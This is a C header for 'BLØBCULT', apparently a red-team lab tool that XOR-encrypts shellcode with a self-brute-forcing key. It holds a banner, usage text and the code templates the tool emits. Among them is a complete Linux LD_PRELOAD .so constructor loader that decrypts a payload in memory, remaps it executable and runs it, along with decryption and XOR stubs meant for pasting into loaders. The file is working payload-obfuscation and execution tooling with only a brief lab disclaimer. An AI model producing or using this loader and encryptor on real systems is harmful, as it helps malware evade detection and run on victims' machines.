/* BLØBCULT — banner, usage, and the snippets the tool emits. Lab only.
 * NOTE: KeyDecryptionFunction / XorFunction / LinuxConstructorStub are printf
 * format strings. The only conversion specifiers are the intended ones (filled
 * from the sizes/hint byte/path); keep any literal '%' escaped as '%%'. */
#pragma once

static const char* Banner =
    "\n"
    " ▄▄▄▄▄▄    ▄▄          ▄▄▄▄ ▄  ▄▄▄▄▄▄       ▄▄▄▄   ▄▄    ▄▄  ▄▄        ▄▄▄▄▄▄▄▄ \n"
    " ██▀▀▀▀██  ██         ██▀▀███  ██▀▀▀▀██   ██▀▀▀▀█  ██    ██  ██        ▀▀▀██▀▀▀ \n"
    " ██    ██  ██        ██  ▄███  ██    ██  ██▀       ██    ██  ██           ██    \n"
    " ███████   ██        ██▄██ ██  ███████   ██        ██    ██  ██           ██    \n"
    " ██    ██  ██        ███▀  ██  ██    ██  ██▄       ██    ██  ██           ██    \n"
    " ██▄▄▄▄██  ██▄▄▄▄▄▄  ███▄▄██   ██▄▄▄▄██   ██▄▄▄▄█  ▀██▄▄██▀  ██▄▄▄▄▄▄     ██    \n"
    " ▀▀▀▀▀▀▀   ▀▀▀▀▀▀▀▀ ▀▀ ▀▀▀▀    ▀▀▀▀▀▀▀      ▀▀▀▀     ▀▀▀▀    ▀▀▀▀▀▀▀▀     ▀▀    \n"
    "\n"
    " BLØBCULT :: XOR shellcode encryptor (self-brute-forcing key)\n"
    " red-team teaching lab -- authorized use only\n\n";

#ifdef _WIN32
static const char* Usage =
    "Usage: blobcult <key|gen-SIZE> <shellcode.bin> <out.bin> [-p] [-q] [-t] [-c|-ps]\n"
    "  key|gen-SIZE  literal key, or generate a 1-9999-byte key (e.g. gen-128)\n"
    "  shellcode.bin raw payload to encrypt\n"
    "  out.bin       encrypted output (key written to Key.bin)\n"
    "  -p  print plaintext components   -q  quiet (omit shellcode)   -t  test locally\n"
    "  -c  emit only the C array        -ps emit only the PowerShell array\n"
    "Generated code is written to stdout; diagnostics go to stderr.\n\n";
#else
static const char* Usage =
    "Usage: blobcult <key|gen-SIZE> <shellcode.bin> <out.bin> [-p] [-q] [-t] [-c|-so]\n"
    "  key|gen-SIZE  literal key, or generate a 1-9999-byte key (e.g. gen-128)\n"
    "  shellcode.bin raw payload to encrypt\n"
    "  out.bin       encrypted output (key written to Key.bin)\n"
    "  -p  print plaintext components   -q  quiet (omit shellcode)   -t  test locally\n"
    "  -c  emit only the C array        -so emit only the Linux .so constructor stub\n"
    "Generated code is written to stdout; diagnostics go to stderr.\n\n";

/* Emitted Linux .so constructor loader. Args: (const char* quoted payload path, BYTE hint). */
static const char* LinuxConstructorStub =
    "// --- Linux .so constructor loader (lab only) ---\n"
    "// Build: gcc -shared -fPIC -O2 -o payload.so loader.c\n"
    "// Run:   LD_PRELOAD=./payload.so /bin/true\n"
    "// Reads Key.bin and the encrypted payload, decrypts in memory, then\n"
    "// mmap(RW) -> mprotect(RX) -> call. That RW->RX transition is the EDR signal.\n"
    "#define _GNU_SOURCE\n"
    "#include <fcntl.h>\n"
    "#include <sys/mman.h>\n"
    "#include <sys/stat.h>\n"
    "#include <unistd.h>\n"
    "#include <stdlib.h>\n"
    "#include <string.h>\n"
    "\n"
    "static int slurp(const char* path, unsigned char** out, size_t* len) {\n"
    "    int fd = open(path, O_RDONLY);\n"
    "    if (fd < 0) return -1;\n"
    "    struct stat st;\n"
    "    if (fstat(fd, &st) != 0 || st.st_size <= 0) { close(fd); return -1; }\n"
    "    *len = (size_t)st.st_size;\n"
    "    *out = malloc(*len);\n"
    "    if (!*out) { close(fd); return -1; }\n"
    "    size_t off = 0;\n"
    "    while (off < *len) {\n"
    "        ssize_t n = read(fd, *out + off, *len - off);\n"
    "        if (n <= 0) { free(*out); close(fd); return -1; }\n"
    "        off += (size_t)n;\n"
    "    }\n"
    "    close(fd);\n"
    "    return 0;\n"
    "}\n"
    "\n"
    "__attribute__((constructor))\n"
    "static void blobcult_run(void) {\n"
    "    unsigned char *enc_key = NULL, *enc_payload = NULL;\n"
    "    size_t key_len = 0, payload_len = 0;\n"
    "    if (slurp(\"Key.bin\", &enc_key, &key_len) != 0) return;\n"
    "    const char* path = getenv(\"BLOBCULT_PAYLOAD\");\n"
    "    if (!path) path = %s;\n"
    "    if (slurp(path, &enc_payload, &payload_len) != 0) { free(enc_key); return; }\n"
    "\n"
    "    unsigned char kb = 0;\n"
    "    while ((unsigned char)(enc_key[0] ^ kb) != 0x%02X) kb++;\n"
    "    for (size_t i = 0; i < key_len; i++)\n"
    "        enc_key[i] = (unsigned char)((enc_key[i] ^ kb) - i);\n"
    "    for (size_t i = 0; i < payload_len; i++)\n"
    "        enc_payload[i] ^= enc_key[i %% key_len];\n"
    "\n"
    "    void* p = mmap(NULL, payload_len, PROT_READ | PROT_WRITE,\n"
    "                   MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);\n"
    "    if (p == MAP_FAILED) { free(enc_key); free(enc_payload); return; }\n"
    "    memcpy(p, enc_payload, payload_len);\n"
    "    if (mprotect(p, payload_len, PROT_READ | PROT_EXEC) != 0) {\n"
    "        munmap(p, payload_len); free(enc_key); free(enc_payload); return;\n"
    "    }\n"
    "    ((void (*)(void))p)();\n"
    "    munmap(p, payload_len);\n"
    "    free(enc_key); free(enc_payload);\n"
    "}\n";
#endif

/* Emitted decrypt stub for the student's loader. Args: (SIZE_T keySize, BYTE hint). */
static const char* KeyDecryptionFunction =
    "// --- paste into your loader: recover the %zu-byte key, hint 0x%02X ---\n"
    "void DecryptKey(unsigned char hint, unsigned char* enc, unsigned char* out, int n) {\n"
    "    unsigned char kb = 0;\n"
    "    while ((unsigned char)(enc[0] ^ kb) != hint) kb++;   // 1-byte brute force\n"
    "    for (int i = 0; i < n; i++) out[i] = (unsigned char)((enc[i] ^ kb) - i);\n"
    "}\n";

/* Emitted XOR stub for the student's loader. Args: (SIZE_T scSize, SIZE_T keySize). */
static const char* XorFunction =
    "// --- paste into your loader: XOR %zu shellcode bytes with the %zu-byte key ---\n"
    "void Xor(unsigned char* data, int dlen, unsigned char* key, int klen) {\n"
    "    for (int i = 0; i < dlen; i++) data[i] ^= key[i %% klen];\n"
    "}\n";
